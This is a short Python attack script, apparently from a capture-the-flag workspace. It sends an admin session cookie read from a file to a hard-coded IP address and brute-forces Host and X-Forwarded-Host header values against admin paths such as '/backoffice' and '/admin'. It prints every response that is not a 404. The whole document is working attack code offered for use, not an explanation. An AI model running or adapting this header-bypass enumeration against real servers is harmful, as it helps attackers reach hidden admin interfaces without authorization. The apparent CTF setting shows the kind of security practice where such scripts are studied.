import sys,time,urllib.request,urllib.error
B="http://20.207.193.56:8796"
TOK=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
hosts=["backoffice","backoffice.continuum.local","admin.continuum.local","room","decisions","boardroom","warroom","situation-room","internal.continuum.local","continuum-backoffice"]
paths=["/room","/decisions","/backoffice","/admin","/dashboard"]
def get(path, headers):
    req=urllib.request.Request(B+path, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=10) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e).encode()[:100]
for h in hosts:
    for p in paths:
        st,body=get(p, {"Host":h,"Cookie":"ct_session="+TOK})
        if st!=404:
            print("HIT",h,p,st,body[:150],flush=True)
        time.sleep(0.4)
# X-Forwarded-Host variants
for h in hosts:
    for p in ["/room","/backoffice","/decisions","/dashboard"]:
        st,body=get(p, {"X-Forwarded-Host":h,"X-Forwarded-Proto":"http","Cookie":"ct_session="+TOK})
        if st!=404:
            print("XFH HIT",h,p,st,body[:150],flush=True)
        time.sleep(0.4)
print("DONE hostpaths")
